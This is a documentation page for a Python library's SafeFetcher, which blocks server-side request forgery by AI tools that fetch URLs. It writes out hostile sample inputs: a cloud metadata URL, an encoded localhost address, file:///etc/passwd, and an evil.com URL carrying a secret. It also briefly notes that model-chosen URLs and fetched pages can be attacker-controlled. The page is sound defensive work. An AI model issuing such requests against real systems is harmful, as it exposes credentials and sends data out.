# Fetching URLs

A tool that opens any URL turns your server into a way in. `http://169.254.169.254/` hands out the
keys of a cloud machine, `http://localhost:8080/admin` trusts whoever asks. The URL comes from the
model, and the model may have it from a web page. This is called server-side request forgery (SSRF).

`SafeFetcher` opens public addresses only:

```python
from soweak.fetch import SafeFetcher, UnsafeURLError

fetcher = SafeFetcher()

def open_page(url):
    try:
        return fetcher.get(url).text
    except (UnsafeURLError, OSError) as error:  # refused; or no answer in time
        return f"could not open the page: {error}"

open_page("http://169.254.169.254/latest/meta-data/")  # -> "could not open the page: the host leads to an address that isn't public"
open_page("http://2130706433/")  # -> "could not open the page: the URL can't be used: Expected 4 octets in '2130706433'"
open_page("file:///etc/passwd")  # -> 'could not open the page: the URL must be http:// or https:// and a host, without a user name'
```

The name is looked up once, every address is checked, and the connection goes to exactly the address
that was checked. So a name that changes its address in between ("DNS rebinding") doesn't help. Every
redirect goes through the same checks. The answer has a `url`, `status`, `headers`, `content` and `text`.

If you know where the tool has to go, say so. This is the strongest setting:

```python
docs = SafeFetcher(allowed_hosts=["docs.example.com"])
try:
    docs.get("https://evil.com/?d=SECRET")
except UnsafeURLError as error:
    message = str(error)
message  # -> "the host isn't one of the allowed hosts"
```

## Options

| Option | Default | Meaning |
| --- | --- | --- |
| `allowed_hosts` | any public host | exact names, also after a redirect |
| `allowed_ports` | 80, 443 | |
| `allowed_networks` | none | networks to accept although they are internal: `["10.1.2.0/24"]` |
| `blocked_networks` | none | networks to refuse although they are public |
| `timeout` | 15 | seconds for everything together |
| `max_bytes` | 5,000,000 | size of the answer, also after unpacking |
| `max_redirects` | 5 | |
| `proxy` | none | proxy settings in the environment are ignored; name the proxy here |

`await fetcher.aget(url)` is the async twin. Headers that you pass to `get` go to the first host only.

## With another HTTP client

`check_url(url)` does the same checks and returns the addresses, for a request that you make yourself:

```python
from soweak.fetch import check_url

check_url("http://93.184.215.14/")  # -> ('93.184.215.14',)
```

This is weaker: the other client looks the name up again and may get another address, and it follows
redirects without asking. Turn its redirects off and check each one.

## Limits

- **The page isn't safe to read.** Give the text to `pipeline.check_retrieval([text])`, and record it with
  [`session.add_untrusted`](tools-and-agents.md#what-a-conversation-has-read).
- **A URL can carry data out** in its path or its host name. Use `allowed_hosts`, or declare the tool with
  `ToolFlow(sends_out=True)`.
- **Servers of yours with a public address** look like any other. Name them in `blocked_networks`; with IPv6
  this is common.
- Only `GET`, no cookies, no HTTP/2.
